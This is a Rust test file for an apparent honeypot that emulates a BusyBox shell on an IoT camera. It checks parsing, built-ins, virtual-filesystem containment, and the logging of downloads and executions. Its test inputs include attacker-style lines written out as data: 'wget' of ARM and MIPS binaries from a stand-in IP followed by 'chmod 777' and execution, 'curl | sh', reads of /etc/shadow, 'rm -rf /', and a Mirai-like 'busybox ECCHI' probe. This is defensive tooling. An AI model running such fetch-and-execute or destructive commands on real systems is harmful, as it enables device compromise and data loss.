//! Unix-like shell emulator: parsing, built-ins over the in-memory filesystem, downloads,
//! execution of dropped files, misses, delays.

mod common;

use std::sync::Arc;

use common::*;
use rsh_base::BoxFuture;
use rsh_clishell::event::{EndReason, MissReason, WriteCause};
use rsh_clishell::hooks::{
    ExecHook, ExecOutcome, ExecRequest, FetchHook, FetchOutcome, FetchRequest, MissContext,
    MissHook, MissResponse,
};
use rsh_clishell::shell::syntax::{self, ParseError, ParseLimits};
use rsh_clishell::shell::{ShellFs, VPath};
use rsh_clishell::{Hooks, ShellEvent};

/// Runs lines without a terminal and returns the output (stdout and stderr interleaved).
async fn run_lines(h: Hooks, login: &str, lines: &str) -> (String, rsh_clishell::SessionSummary) {
    let mut s = shell_session(h, line_mode(), login);
    let (out, sum) = drive(&mut s, lines.as_bytes()).await;
    let t = show(&out);
    // Drop the banner.
    let t = t
        .strip_prefix("\n\nBusyBox v1.00-illustrative built-in shell (ash)\n\n")
        .unwrap_or(&t)
        .to_owned();
    (t, sum)
}

async fn root(lines: &str) -> String {
    let (h, _) = hooks();
    run_lines(h, "root", lines).await.0
}

async fn exec(h: Hooks, login: &str, cmd: &str) -> rsh_clishell::ExecResult {
    let mut s = shell_session(h, line_mode(), login);
    s.exec(cmd.as_bytes()).await
}

#[test]
fn parser_lists_pipelines_and_errors() {
    let l = ParseLimits {
        max_tokens: 512,
        max_commands: 64,
    };
    let s = syntax::parse(b"a 'b c' \"d $X\" | e >f 2>&1 && g || h; i &", l).expect("parse");
    assert_eq!(s.items.len(), 2);
    let (first, bg) = &s.items[0];
    assert!(!bg);
    assert_eq!(first.first.cmds.len(), 2);
    assert_eq!(first.rest.len(), 2);
    assert!(s.items[1].1, "trailing & marks background");
    assert!(matches!(
        syntax::parse(b"echo 'abc", l),
        Err(ParseError::Unterminated(_))
    ));
    assert!(syntax::parse(b"echo a |", l).is_err());
    assert!(matches!(
        syntax::parse(b"for i in 1; do echo; done", l),
        Err(ParseError::Unsupported(_))
    ));
    let tight = ParseLimits {
        max_tokens: 4,
        max_commands: 64,
    };
    assert!(matches!(
        syntax::parse(b"a b c d e f g", tight),
        Err(ParseError::TooComplex)
    ));
}

#[tokio::test]
async fn quoting_variables_and_lists() {
    let t = root(concat!(
        "echo 'a  b' \"c  d\" e\\ f\n",
        "X=hello; echo \"$X world\" ${X}x '$X'\n",
        "false || echo no; true && echo yes; false && echo never\n",
        "echo $?\n",
        "echo $(echo inner) \"$(printf '%s-%d' a 5)\"\n",
        "echo -n abc; echo -e 'x\\ty'\n",
    ))
    .await;
    assert_eq!(
        t,
        "a  b c  d e f\nhello world hellox $X\nno\nyes\n1\ninner a-5\nabcx\ty\n"
    );
}

#[tokio::test]
async fn pipelines_between_built_ins() {
    let t = root(concat!(
        "cat /etc/passwd | grep -v nobody | cut -d: -f1,7 | sort -r\n",
        "echo a b c | tr a-z A-Z\n",
        "cat /var/log/messages | awk '{print $5}' | head -n 2\n",
        "printf 'b\\na\\nb\\n' | sort | uniq -c\n",
        "echo hello | base64 | base64 -d\n",
        "grep -c kernel /var/log/messages\n",
        "wc -l /etc/passwd\n",
        "tail -n 1 /etc/group\n",
    ))
    .await;
    assert_eq!(
        t,
        concat!(
            "root:/bin/sh\nadmin:/bin/sh\n",
            "A B C\n",
            "syslog:\nkernel:\n",
            "      1 a\n      2 b\n",
            "hello\n",
            "1\n",
            "        3 /etc/passwd\n",
            "nogroup:x:65534:\n",
        )
    );
}

#[tokio::test]
async fn files_and_redirections() {
    let (h, obs) = hooks();
    let (t, _) = run_lines(
        h,
        "root",
        concat!(
            "cd /tmp && pwd\n",
            "echo one > f; echo two >> f; cat f\n",
            "mkdir -p d/e && touch d/e/g && ls d/e\n",
            "cp f d/copy; mv d/copy d/moved; ls d\n",
            "rm f; cat f\n",
            "cat < /etc/hostname\n",
            "ls /nonexistent 2>/dev/null; echo $?\n",
            "echo err 1>&2 2>/dev/null\n",
        ),
    )
    .await;
    assert_eq!(
        t,
        concat!(
            "/tmp\n",
            "one\ntwo\n",
            "g\n",
            "e\nmoved\n",
            "cat: f: No such file or directory\n",
            "cam-0042\n",
            "1\n",
            "err\n",
        )
    );
    let ev = obs.events();
    assert!(ev.iter().any(|e| matches!(
        e,
        ShellEvent::FileWritten { path, cause: WriteCause::Redirect, bytes: 8, .. } if path == "/tmp/f"
    )));
    assert!(
        ev.iter()
            .any(|e| matches!(e, ShellEvent::FileDeleted { path } if path == "/tmp/f"))
    );
    assert!(
        ev.iter()
            .any(|e| matches!(e, ShellEvent::DirectoryChanged { to, .. } if to == "/tmp"))
    );
}

#[tokio::test]
async fn listing_formats() {
    let t = root("ls /home/admin\nls -a /home/admin\nls -l /home/admin\nls -ld /tmp\n").await;
    assert_eq!(
        t,
        concat!(
            "notes.txt\n",
            ".\n..\n.profile\nnotes.txt\n",
            "total 4\n-rw-r--r-- 1 admin admin 36 Dec 29 09:20 notes.txt\n",
            "drwxrwxrwt 2 root root 4096 Jan  1 00:00 /tmp\n",
        )
    );
}

#[tokio::test]
async fn identity_and_system_templates() {
    let t = root("id\nwhoami\nuname -a\nhostname\n").await;
    assert_eq!(
        t,
        concat!(
            "uid=0(root) gid=0(root) groups=0(root),10(wheel)\n",
            "root\n",
            "Linux cam-0042 3.10.14-illustrative #1 PREEMPT Mon Jan 1 00:00:00 UTC 2024 armv7l GNU/Linux\n",
            "cam-0042\n",
        )
    );
    let (h, _) = hooks();
    let (t, _) = run_lines(h, "admin", "id\ncd\npwd\n").await;
    assert_eq!(
        t,
        "uid=1000(admin) gid=1000(admin) groups=1000(admin),10(wheel)\n/home/admin\n"
    );
}

#[tokio::test]
async fn permissions_apply_to_unprivileged_users() {
    let (h, _) = hooks();
    let (t, _) = run_lines(
        h,
        "admin",
        "cat /etc/shadow; echo $?\nls /root\ncd /root\necho x > /etc/passwd\nrm -rf /\n",
    )
    .await;
    assert_eq!(
        t,
        concat!(
            "cat: /etc/shadow: Permission denied\n1\n",
            "ls: can't open '/root': Permission denied\n",
            "-sh: cd: can't cd to /root: Permission denied\n",
            "-sh: can't create /etc/passwd: Permission denied\n",
            "rm: can't remove '/'\n",
        )
    );
}

#[tokio::test]
async fn path_tricks_never_leave_the_virtual_root() {
    let t = root(concat!(
        "cd ../../../../..; pwd\n",
        "cat /../../../etc/hostname\n",
        "cd /tmp; cat ../../../../../../etc/hostname\n",
        "ls /..\n",
        "ln -s ../../../../../../ up; cd up; pwd; ls\n",
    ))
    .await;
    let root_listing = "bin\ndev\netc\nhome\nproc\nroot\nsbin\ntmp\nusr\nvar\n";
    assert_eq!(
        t,
        format!("/\ncam-0042\ncam-0042\n{root_listing}/tmp/up\n{root_listing}")
    );
    // The filesystem itself refuses names it cannot hold.
    let fs = fs();
    let deep = format!("/{}", "a/".repeat(100));
    assert!(VPath::resolve(&VPath::root(), &deep, 64, 255).is_err());
    assert!(
        fs.stat(&VPath::parse("/../../etc/passwd").expect("path"))
            .is_ok()
    );
}

#[tokio::test]
async fn unknown_commands_are_misses_with_the_dialect_text() {
    let (h, obs) = hooks();
    let (t, sum) = run_lines(h, "root", "nosuchcmd -x\n").await;
    assert_eq!(t, "-sh: nosuchcmd: not found\n");
    assert!(sum.degraded);
    assert!(obs.events().iter().any(|e| matches!(
        e,
        ShellEvent::Miss {
            reason: MissReason::UnknownCommand,
            ..
        }
    )));
}

#[tokio::test]
async fn syntax_errors_are_exact_and_unsupported_syntax_is_a_miss() {
    let (h, _) = hooks();
    let (t, sum) = run_lines(h, "root", "echo a |\n").await;
    assert!(t.starts_with("-sh: syntax error: unexpected"), "{t}");
    assert!(!sum.degraded);
    let (h, obs) = hooks();
    let (_, sum) = run_lines(h, "root", "select i in 1 2; do echo $i; done\n").await;
    assert!(sum.degraded);
    assert!(obs.events().iter().any(|e| matches!(
        e,
        ShellEvent::Miss {
            reason: MissReason::UnsupportedSyntax { .. },
            ..
        }
    )));
}

struct Synthetic;

impl MissHook for Synthetic {
    fn on_miss<'a>(&'a self, ctx: &'a MissContext) -> BoxFuture<'a, MissResponse> {
        let text = format!("generated for {}\n", ctx.words.join(" ")).into_bytes();
        Box::pin(async move {
            MissResponse::Text {
                text,
                exit_status: 0,
                synthetic: true,
            }
        })
    }
}

#[tokio::test]
async fn a_miss_hook_may_answer_with_synthetic_text() {
    let (mut h, obs) = hooks();
    h.miss = Arc::new(Synthetic);
    let (t, sum) = run_lines(h, "root", "iptables -L\n").await;
    assert_eq!(t, "generated for iptables -L\n");
    assert!(sum.synthetic);
    assert!(!sum.degraded);
    assert!(obs.events().iter().any(|e| matches!(
        e,
        ShellEvent::Output {
            source: rsh_clishell::ResponseSource::Synthetic,
            ..
        }
    )));
}

/// Serves an ARM ELF for `.arm7` URLs, a script for `.sh`, refuses the rest.
struct Payloads;

fn elf(machine: u16) -> Vec<u8> {
    let mut v = b"\x7fELF\x01\x01\x01".to_vec();
    v.resize(18, 0);
    v.extend_from_slice(&machine.to_le_bytes());
    v.resize(64, 0);
    v
}

impl FetchHook for Payloads {
    fn fetch<'a>(&'a self, req: &'a FetchRequest) -> BoxFuture<'a, FetchOutcome> {
        let out = if req.url.ends_with(".arm7") {
            FetchOutcome::Fetched {
                status: 200,
                content_type: None,
                body: elf(40),
            }
        } else if req.url.ends_with(".mips") {
            FetchOutcome::Fetched {
                status: 200,
                content_type: None,
                body: elf(8),
            }
        } else if req.url.ends_with(".sh") {
            FetchOutcome::Fetched {
                status: 200,
                content_type: Some("text/x-sh".into()),
                body: b"#!/bin/sh\necho stage2 $1\ncd /tmp\necho done > marker\n".to_vec(),
            }
        } else if req.url.contains("missing") {
            FetchOutcome::HttpError {
                status: 404,
                reason: "Not Found".into(),
            }
        } else {
            FetchOutcome::ConnectionRefused
        };
        Box::pin(async move { out })
    }
}

#[tokio::test]
async fn downloads_are_captured_saved_and_executions_reported() {
    let (mut h, obs) = hooks();
    h.fetch = Arc::new(Payloads);
    let (t, _) = run_lines(
        h,
        "root",
        concat!(
            "cd /tmp; wget http://198.51.100.7/bins/x.arm7 -O x; chmod 777 x; ./x scan; echo $?\n",
            "wget -q http://198.51.100.7/bins/y.mips && chmod +x y.mips && ./y.mips\n",
            "curl -s http://198.51.100.7/i.sh | sh -s arg\n",
            "cat marker\n",
            "wget http://198.51.100.7/missing.bin; echo $?\n",
            "wget http://198.51.100.7/bins/y.mips\n",
        ),
    )
    .await;
    assert_eq!(
        t,
        concat!(
            "Connecting to 198.51.100.7\nx                    100% |*******************************| 64  0:00:00 ETA\n",
            "Segmentation fault\n139\n",
            "-sh: ./y.mips: not found\n",
            "stage2 arg\n",
            "done\n",
            "Connecting to 198.51.100.7\nwget: server returned error: HTTP/1.1 404 Not Found\n1\n",
            "wget: y.mips: File exists\n",
        )
    );
    let ev = obs.events();
    let downloads: Vec<(&str, &str, Option<&str>)> = ev
        .iter()
        .filter_map(|e| match e {
            ShellEvent::DownloadAttempt {
                url,
                outcome,
                saved_as,
                ..
            } => Some((url.as_str(), outcome.as_str(), saved_as.as_deref())),
            _ => None,
        })
        .collect();
    assert_eq!(
        downloads,
        vec![
            ("http://198.51.100.7/bins/x.arm7", "fetched", Some("/tmp/x")),
            (
                "http://198.51.100.7/bins/y.mips",
                "fetched",
                Some("/tmp/y.mips")
            ),
            ("http://198.51.100.7/i.sh", "fetched", None),
            ("http://198.51.100.7/missing.bin", "http_error", None),
            ("http://198.51.100.7/bins/y.mips", "fetched", None),
        ]
    );
    let execs: Vec<(&str, &str, &str)> = ev
        .iter()
        .filter_map(|e| match e {
            ShellEvent::ExecutionAttempt {
                path,
                kind,
                outcome,
                ..
            } => Some((path.as_str(), kind.as_str(), outcome.as_str())),
            _ => None,
        })
        .collect();
    assert_eq!(
        execs,
        vec![
            ("./x", "elf", "outcome"),
            ("./y.mips", "elf", "outcome"),
            ("-", "script", "interpreted"),
        ]
    );
    assert!(
        ev.iter()
            .any(|e| matches!(e, ShellEvent::FileModeChanged { mode: 0o777, .. }))
    );
}

struct Sandbox;

impl ExecHook for Sandbox {
    fn on_exec<'a>(&'a self, req: &'a ExecRequest) -> BoxFuture<'a, ExecOutcome> {
        let out = ExecOutcome::Output {
            stdout: format!("sandboxed {} {}\n", req.path, &req.sha256[..8]).into_bytes(),
            stderr: Vec::new(),
            exit_status: 3,
            synthetic: false,
        };
        Box::pin(async move { out })
    }
}

#[tokio::test]
async fn an_exec_hook_can_answer_for_a_dropped_file() {
    let (mut h, _) = hooks();
    h.fetch = Arc::new(Payloads);
    h.exec = Arc::new(Sandbox);
    let (t, _) = run_lines(
        h,
        "root",
        "cd /tmp; wget -q http://h/x.arm7; chmod +x x.arm7; ./x.arm7; echo $?\n",
    )
    .await;
    assert!(t.starts_with("sandboxed /tmp/x.arm7 "), "{t}");
    assert!(t.ends_with("\n3\n"), "{t}");
}

#[tokio::test]
async fn busybox_applets_and_path_commands() {
    let t = root(
        "busybox ECCHI; echo $?\n/bin/busybox echo hi\n/bin/echo via path\nll /etc/hostname\n",
    )
    .await;
    assert_eq!(
        t,
        concat!(
            "ECCHI: applet not found\n127\n",
            "hi\n",
            "via path\n",
            "-rw-r--r-- 1 root root 9 Jan  1 00:00 /etc/hostname\n",
        )
    );
}

#[tokio::test]
async fn exec_requests_return_streams_and_status() {
    let (h, obs) = hooks();
    let r = exec(h, "root", "echo out; cat /nope; exit 4").await;
    assert_eq!(r.stdout, b"out\n");
    assert_eq!(r.stderr, b"cat: /nope: No such file or directory\n");
    assert_eq!(r.exit_status, 4);
    assert!(obs.events().iter().any(|e| matches!(
        e,
        ShellEvent::SessionEnded {
            reason: EndReason::ExecComplete,
            ..
        }
    )));
}

#[tokio::test]
async fn terminal_session_with_completion_and_history() {
    let (h, _) = hooks();
    let mut s = shell_session(h, pty(), "root");
    let (out, sum) = drive(&mut s, b"cat /etc/hostn\t\r\x1b[A\x15ech\tok\rexit\r").await;
    let t = show(&out);
    assert!(
        t.contains("root@cam-0042:~# cat /etc/hostname \r\ncam-0042\r\n"),
        "{t:?}"
    );
    assert!(t.contains("root@cam-0042:~# cat /etc/hostname "), "{t:?}");
    assert!(t.contains("echo ok\r\nok\r\n"), "{t:?}");
    assert_eq!(sum.end_reason, Some(EndReason::Logout));
}

#[tokio::test(start_paused = true)]
async fn slow_commands_are_delayed() {
    let (mut h, _) = hooks();
    h.fetch = Arc::new(Payloads);
    let mut opts = pty();
    opts.skip_delays = false;
    let mut s = shell_session(h, opts, "root");
    let started = tokio::time::Instant::now();
    drive(&mut s, b"sleep 2\rwget -q http://h/a.sh -O /dev/null\r").await;
    let elapsed = started.elapsed();
    // 2 s of sleep plus wget's 400–600 ms.
    assert!(
        elapsed >= std::time::Duration::from_millis(2400),
        "{elapsed:?}"
    );
    assert!(
        elapsed <= std::time::Duration::from_millis(2700),
        "{elapsed:?}"
    );
}

#[tokio::test]
async fn limits_end_sessions() {
    let (h, _) = hooks();
    let mut p = params(h);
    p.limits.max_commands_per_session = 2;
    let mut s = rsh_clishell::ShellSession::shell(
        busybox(),
        shell_persona("root"),
        Box::new(fs()),
        p,
        line_mode(),
    )
    .expect("session");
    let (_, sum) = drive(&mut s, b"true\ntrue\ntrue\n").await;
    assert_eq!(sum.end_reason, Some(EndReason::CommandLimit));
    assert_eq!(sum.commands, 2);
}

#[test]
fn memfs_state_survives_the_session_for_persistence() {
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .expect("runtime");
    let fs = rt.block_on(async {
        let (h, _) = hooks();
        let mut s = shell_session(h, line_mode(), "root");
        drive(&mut s, b"echo persisted > /tmp/keep\n").await;
        s.into_fs().expect("fs")
    });
    let data = fs
        .read(&VPath::parse("/tmp/keep").expect("path"), 100)
        .expect("file");
    assert_eq!(data, b"persisted\n");
}

#[tokio::test]
async fn variables_are_bounded() {
    let (h, obs) = hooks();
    let mut p = params(h);
    p.limits.max_variables = 12;
    p.limits.max_variable_bytes = 4;
    let mut s = rsh_clishell::ShellSession::shell(
        busybox(),
        shell_persona("root"),
        Box::new(fs()),
        p,
        line_mode(),
    )
    .expect("session");
    let (out, _) = drive(
        &mut s,
        b"A=abcdefgh; echo $A\nB=1; C=2; D=3; E=4; F=5; G=6; echo $G.\n",
    )
    .await;
    let t = show(&out);
    assert!(t.ends_with("abcd\n.\n"), "{t:?}");
    assert!(
        obs.events()
            .iter()
            .any(|e| matches!(e, ShellEvent::Anomaly { kind, .. } if kind == "variable_limit"))
    );
}
